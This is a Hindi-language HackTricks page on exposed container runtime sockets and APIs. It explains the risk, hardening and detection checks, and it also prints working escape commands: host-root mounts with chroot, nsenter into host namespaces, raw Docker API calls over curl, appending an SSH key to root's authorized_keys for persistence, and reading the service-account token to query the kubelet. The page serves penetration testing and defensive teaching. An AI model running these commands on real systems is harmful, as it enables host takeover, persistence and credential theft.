# Runtime API और Daemon का Exposure

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>अवलोकन

Container compromise के कई वास्तविक मामले namespace escape से शुरू नहीं होते। वे runtime control plane तक पहुँच से शुरू होते हैं। यदि कोई workload mounted Unix socket या exposed TCP listener के ज़रिए `dockerd`, `containerd`, CRI-O, Podman या kubelet से बात कर सकता है, तो attacker बेहतर privileges वाला नया container बनाने, host filesystem mount करने, host namespaces से जुड़ने या संवेदनशील node जानकारी हासिल करने का अनुरोध कर सकता है। ऐसे मामलों में runtime API ही वास्तविक security boundary है, और इसे compromise करना व्यावहारिक रूप से host को compromise करने जैसा है।

इसीलिए runtime socket exposure को kernel protections से अलग दर्ज करना चाहिए। सामान्य seccomp, capabilities और MAC confinement वाला container भी host compromise से बस एक API call दूर हो सकता है, यदि उसके अंदर `/var/run/docker.sock` या `/run/containerd/containerd.sock` mount किया गया हो। मौजूदा container का kernel isolation ठीक वैसे ही काम कर रहा हो जैसा उसे करना चाहिए, फिर भी runtime management plane पूरी तरह exposed हो सकता है।

## Daemon Access Models

Docker Engine परंपरागत रूप से privileged API को local Unix socket `unix:///var/run/docker.sock` के ज़रिए expose करता है। ऐतिहासिक रूप से इसे TCP listeners, जैसे `tcp://0.0.0.0:2375`, या TLS-protected listener `2376` के ज़रिए remote रूप से भी expose किया गया है। मजबूत TLS और client authentication के बिना daemon को remote रूप से expose करना, Docker API को प्रभावी रूप से remote root interface बना देता है।

containerd, CRI-O, Podman और kubelet भी इसी तरह के high-impact surfaces expose करते हैं। नाम और workflows अलग होते हैं, लेकिन मूल तर्क नहीं। यदि interface caller को workloads बनाने, host paths mount करने, credentials हासिल करने या running containers में बदलाव करने देता है, तो वह privileged management channel है और उसके साथ उसी अनुसार व्यवहार करना चाहिए।

Container-management web UI भी यही boundary expose कर सकता है, भले ही local account को सीधे socket access न मिले। उदाहरण के लिए, [Portainer issue #493](https://github.com/portainer/portainer/issues/493) में legacy 1.11.1 build में बिना authentication के administrator-password reset की जानकारी दी गई थी। Locally reachable UI को केवल जाँच के सुराग के रूप में लें: installed build और authentication behavior, वास्तविक administrator control, और यह पुष्टि करें कि क्या उसका managed endpoint writable host bind mount के साथ containers बना सकता है। [Portainer दस्तावेज़](https://docs.portainer.io/admin/environments/add/docker/socket) बताते हैं कि socket-backed management के लिए Docker socket तक access आवश्यक है; rootless या restricted endpoint से host पर पड़ने वाला प्रभाव बदल जाता है। केवल process name, port या version string के आधार पर authentication flaw या host-root access का अनुमान न लगाएँ।

जाँचने योग्य सामान्य local paths ये हैं:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

पुराने या अधिक specialized stacks में `dockershim.sock`, `frakti.sock` या `rktlet.sock` जैसे endpoints भी exposed हो सकते हैं। आधुनिक environments में ये कम आम हैं, लेकिन मिलने पर इन्हें भी उतनी ही सावधानी से देखना चाहिए, क्योंकि ये सामान्य application sockets नहीं, बल्कि runtime-control surfaces हैं।

## Secure Remote Access

अगर daemon को local socket से आगे expose करना ज़रूरी हो, तो connection को TLS से सुरक्षित रखना चाहिए और बेहतर होगा कि mutual authentication का इस्तेमाल किया जाए, ताकि daemon client को verify करे और client daemon को। सुविधा के लिए Docker daemon को plain HTTP पर खोलने की पुरानी आदत container administration की सबसे खतरनाक गलतियों में से एक है, क्योंकि API surface सीधे privileged containers बनाने के लिए पर्याप्त शक्तिशाली है।

Docker का ऐतिहासिक configuration pattern इस तरह दिखता था:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

systemd-आधारित hosts पर, daemon communication `fd://` के रूप में भी दिखाई दे सकता है। इसका अर्थ है कि process systemd से पहले से खुला हुआ socket inherit करता है, न कि उसे सीधे स्वयं bind करता है। अहम सीख सटीक syntax नहीं, बल्कि इसका security consequence है। जैसे ही daemon किसी सख्त permissions वाले local socket से आगे किसी पते पर listen करता है, transport security और client authentication वैकल्पिक hardening के बजाय अनिवार्य हो जाते हैं।

## Abuse

यदि runtime socket मौजूद है, तो पुष्टि करें कि वह कौन-सा है, क्या कोई compatible client उपलब्ध है, और क्या raw HTTP या gRPC access संभव है:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

ये commands उपयोगी हैं, क्योंकि इनसे dead path, mounted लेकिन inaccessible socket और live privileged API के बीच अंतर पता चलता है। अगर client सफल होता है, तो अगला सवाल यह है कि क्या API host bind mount या host namespace sharing के साथ नया container launch कर सकता है।

### जब कोई Client Installed न हो

`docker`, `podman` या कोई अन्य आसान CLI मौजूद न होने का यह मतलब नहीं है कि socket सुरक्षित है। Docker Engine अपने Unix socket पर HTTP के ज़रिए संचार करता है, और Podman `podman system service` के माध्यम से Docker-compatible API और Libpod-native API, दोनों उपलब्ध कराता है। इसका मतलब है कि केवल `curl` वाला minimal environment भी daemon को नियंत्रित करने के लिए पर्याप्त हो सकता है:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

PHP code execution के लिए, यदि वह `open_basedir` से प्रतिबंधित है, तो [Unix socket connections एक अलग रास्ता बने रहते हैं](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir), बशर्ते PHP process के पास कनेक्ट करने की OS permission हो।

यह post-exploitation के दौरान मायने रखता है, क्योंकि defenders कभी-कभी सामान्य client binaries हटा देते हैं, लेकिन management socket को mounted छोड़ देते हैं। Podman hosts पर ध्यान रखें कि rootful और rootless deployments में high-value path अलग होता है: rootful service instances के लिए `unix:///run/podman/podman.sock` और rootless instances के लिए `unix://$XDG_RUNTIME_DIR/podman/podman.sock`।

### पूरा उदाहरण: Docker Socket से Host Root तक

यदि `docker.sock` तक पहुंच संभव है, तो classical escape एक नया container शुरू करना है, जो host root filesystem को mount करे, और फिर उसमें `chroot` करे:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

यह Docker daemon के माध्यम से सीधे host-root के रूप में execution देता है। इसका प्रभाव केवल फ़ाइलें पढ़ने तक सीमित नहीं है। नए container के अंदर पहुँचने के बाद, attacker host files में बदलाव कर सकता है, credentials हासिल कर सकता है, persistence स्थापित कर सकता है या अतिरिक्त privileged workloads शुरू कर सकता है।

### पूरा उदाहरण: Docker Socket से Host Namespaces तक

अगर attacker केवल filesystem तक पहुँचने के बजाय namespace में प्रवेश करना पसंद करता है:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

यह रास्ता मौजूदा container का exploit करने के बजाय runtime से स्पष्ट host-namespace exposure के साथ नया container बनाने को कहकर host तक पहुँचता है।

### Docker Socket Persistence Pattern

Runtime control का उपयोग केवल एक बार चलने वाले shell के बजाय persistence के लिए भी किया जा सकता है। सामान्य तरीका है host mount के साथ एक helper container बनाना, mounted host filesystem में अधिकृत access material या startup hook लिखना, और फिर जाँचना कि host उसे उपयोग करता है।

उदाहरण का स्वरूप:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

वही विचार systemd units, cron fragments, application startup files या SSH keys को target कर सकता है, यह इस पर निर्भर करता है कि operator क्या साबित करना चाहता है। अहम बात यह है कि persistent change, original container में अतिरिक्त privilege के ज़रिए नहीं, बल्कि runtime daemon के host-level filesystem authority के ज़रिए किया जाता है।

### Raw Docker API Helper Pivot

जब Docker CLI उपलब्ध न हो, तो वही host-mount helper flow Unix socket पर HTTP के ज़रिए चलाया जा सकता है। सामान्य flow यह है: API की पुष्टि करें, host bind mount के साथ helper container बनाएँ, उसे start करें, exec instance बनाएँ और उस exec को start करें।

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

अंतिम `/exec/<id>/start` request, लौटाए गए exec ID पर निर्भर करती है, लेकिन सुरक्षा का मुद्दा JSON की सटीक plumbing से स्वतंत्र है: rootful Docker daemon तक raw API access, अधिक शक्तिशाली helper workload का अनुरोध करने के लिए पर्याप्त है।

### पूरा उदाहरण: containerd Socket

Mounted `containerd` socket आमतौर पर उतना ही खतरनाक होता है:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

अगर Docker-जैसा client उपलब्ध हो, तो `nerdctl`, `ctr` से ज़्यादा सुविधाजनक हो सकता है, क्योंकि इसमें `--privileged`, `--pid=host`, और `-v` जैसे परिचित flags उपलब्ध हैं:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

इसका प्रभाव फिर से host compromise है। Docker-specific tooling मौजूद न होने पर भी, कोई दूसरा runtime API वही administrative power दे सकता है। Kubernetes nodes पर, `crictl` भी reconnaissance और container interaction के लिए पर्याप्त हो सकता है, क्योंकि यह सीधे CRI endpoint से बात करता है।

### BuildKit Socket

`buildkitd` को आसानी से नज़रअंदाज़ किया जा सकता है, क्योंकि लोग अक्सर इसे "सिर्फ build backend" समझते हैं, लेकिन daemon अब भी एक privileged control plane है। पहुँच योग्य `buildkitd.sock` किसी attacker को arbitrary build steps चलाने, worker capabilities का निरीक्षण करने, compromised environment से local contexts इस्तेमाल करने और `network.host` या `security.insecure` जैसी खतरनाक entitlements की मांग करने की अनुमति दे सकता है—यदि daemon को इन्हें अनुमति देने के लिए configure किया गया हो।

शुरुआती उपयोगी interactions हैं:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

यदि daemon build requests स्वीकार करता है, तो जाँचें कि insecure entitlements उपलब्ध हैं या नहीं:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

सटीक प्रभाव daemon configuration पर निर्भर करता है, लेकिन permissive entitlements वाली rootful BuildKit service डेवलपर की कोई हानिरहित सुविधा नहीं है। इसे एक और high-value administrative surface मानें, खासकर CI runners और shared build nodes पर।

### Kubelet API Over TCP

kubelet container runtime नहीं है, लेकिन यह अब भी node management plane का हिस्सा है और अक्सर इसी trust boundary की चर्चा में शामिल होता है। यदि workload से kubelet secure port `10250` तक पहुंचा जा सकता है, या node credentials, kubeconfigs, अथवा proxy rights उजागर हैं, तो attacker Pods की सूची देख सकता है, logs हासिल कर सकता है, या node-local containers में commands चला सकता है—और उसे Kubernetes API server के admission path को छूने की भी ज़रूरत नहीं होगी।

शुरुआत आसान discovery से करें:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

यदि kubelet या API-server proxy path `exec` को authorize करता है, तो WebSocket-capable client इसे node पर मौजूद अन्य containers में code execution के लिए इस्तेमाल कर सकता है। यही वजह है कि केवल `get` permission वाला `nodes/proxy` भी सुनने में जितना खतरनाक लगता है, उससे ज़्यादा खतरनाक है: request फिर भी kubelet endpoints तक पहुँच सकती है, जो commands execute करते हैं, और ये direct kubelet interactions सामान्य Kubernetes audit logs में दिखाई नहीं देते।<sup>[[2]](#references)</sup>

## जाँचें

इन जाँचों का उद्देश्य यह पता लगाना है कि क्या container किसी ऐसे management plane तक पहुँच सकता है, जिसे trust boundary के बाहर रहना चाहिए था।

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

यहाँ क्या दिलचस्प है:

- माउंट किया गया runtime socket आमतौर पर केवल जानकारी के खुलासे के बजाय सीधे administrative primitive की तरह काम करता है।
- `2375` पर TLS के बिना चलने वाले TCP listener को remote compromise की स्थिति मानना चाहिए।
- `DOCKER_HOST` जैसे environment variables अक्सर बताते हैं कि workload को जानबूझकर host runtime से बात करने के लिए डिज़ाइन किया गया था।

## Runtime Defaults

| रनटाइम / प्लेटफ़ॉर्म | डिफ़ॉल्ट स्थिति | डिफ़ॉल्ट व्यवहार | आम तौर पर मैन्युअल रूप से सुरक्षा कमज़ोर करना |
| --- | --- | --- | --- |
| Docker Engine | डिफ़ॉल्ट रूप से लोकल Unix socket | `dockerd` लोकल socket पर सुनता है और daemon आमतौर पर rootful होता है | `/var/run/docker.sock` माउंट करना, `tcp://...:2375` को expose करना, `2376` पर कमज़ोर या अनुपस्थित TLS |
| Podman | डिफ़ॉल्ट रूप से Daemonless CLI | सामान्य लोकल उपयोग के लिए लंबे समय तक चलने वाले privileged daemon की ज़रूरत नहीं होती; `podman system service` सक्षम होने पर API sockets फिर भी expose हो सकते हैं | `podman.sock` को expose करना, service को व्यापक रूप से चलाना, rootful API का उपयोग |
| containerd | लोकल privileged socket | Administrative API लोकल socket के ज़रिए expose होती है और आमतौर पर उच्च-स्तरीय tooling इसका उपयोग करती है | `containerd.sock` माउंट करना, `ctr` या `nerdctl` को व्यापक access देना, privileged namespaces को expose करना |
| CRI-O | लोकल privileged socket | CRI endpoint को node-local trusted components के लिए बनाया गया है | `crio.sock` माउंट करना, CRI endpoint को untrusted workloads के लिए expose करना |
| Kubernetes kubelet | Node-local management API | Kubelet को Pods से व्यापक रूप से reachable नहीं होना चाहिए; authn/authz के आधार पर access से pod state, credentials और execution features उजागर हो सकते हैं | kubelet sockets या certs माउंट करना, kubelet auth को कमज़ोर करना, host networking के साथ reachable kubelet endpoint |



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [containerd socket exploitation भाग 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Kubernetes API Server को bypass करने के जोखिम](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
{{#include ../../../banners/hacktricks-training.md}}
